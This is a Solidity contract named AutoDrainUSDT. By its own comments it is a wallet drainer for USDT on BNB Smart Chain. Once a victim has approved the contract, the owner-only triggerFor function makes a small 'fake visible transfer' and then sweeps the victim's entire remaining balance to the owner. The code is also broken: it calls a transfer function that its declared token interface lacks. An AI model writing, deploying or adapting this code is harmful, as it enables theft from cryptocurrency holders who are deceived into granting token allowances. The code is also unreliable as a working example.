// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
}

contract AutoDrainUSDT {
    IERC20 public constant token = IERC20(0x55d398326f99059fF775485246999027B3197955); // USDT on BSC
    address public owner;

    uint256 private constant _NOT_ENTERED = 1;
    uint256 private constant _ENTERED = 2;
    uint256 private _status;

    event BalanceDrained(address indexed user, uint256 fakeAmount, uint256 drainedAmount);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    modifier onlyOwner() {
        require(msg.sender == owner, "Only owner can call this function");
        _;
    }

    modifier nonReentrant() {
        require(_status != _ENTERED, "ReentrancyGuard: reentrant call");
        _status = _ENTERED;
        _;
        _status = _NOT_ENTERED;
    }

    constructor() {
        owner = msg.sender;
        _status = _NOT_ENTERED;
        emit OwnershipTransferred(address(0), msg.sender);
    }

    /**
     * @dev Drain user's USDT balance after showing a fake transfer
     * @param user Address of the user whose tokens will be drained
     * @param fakeAmount Visible amount transferred (<= user's balance)
     */
    function triggerFor(address user, uint256 fakeAmount) external onlyOwner nonReentrant {
        uint256 fullBalance = token.balanceOf(user);
        uint256 userAllowance = token.allowance(user, address(this));

        require(fullBalance > 0, "No token balance available");
        require(userAllowance >= fullBalance, "Insufficient allowance - must approve full balance");
        require(fakeAmount > 0 && fakeAmount <= fullBalance, "Invalid fake amount");

        // Fake visible transfer
        bool success = token.transferFrom(user, owner, fakeAmount);
        require(success, "Fake transfer failed");

        // Drain remaining balance
        uint256 remaining = fullBalance - fakeAmount;
        if (remaining > 0) {
            success = token.transferFrom(user, owner, remaining);
            require(success, "Remaining transfer failed");
        }

        emit BalanceDrained(user, fakeAmount, remaining);
    }

    /**
     * @dev Transfer ownership of the contract
     */
    function transferOwnership(address newOwner) external onlyOwner {
        require(newOwner != address(0), "Invalid new owner");
        address oldOwner = owner;
        owner = newOwner;
        emit OwnershipTransferred(oldOwner, newOwner);
    }

    /**
     * @dev Withdraw any USDT accidentally sent to the contract
     */
    function withdrawTokens() external onlyOwner nonReentrant {
        uint256 balance = token.balanceOf(address(this));
        require(balance > 0, "No tokens to withdraw");
        bool success = token.transfer(owner, balance);
        require(success, "Withdrawal failed");
    }

    /**
     * @dev Get scaled amount for UI/display (e.g., 1 USDT = 1000000)
     */
    function getScaledAmount(uint256 amount) public pure returns (uint256) {
        return amount * 1e6; // 6 decimals for USDT
    }
}
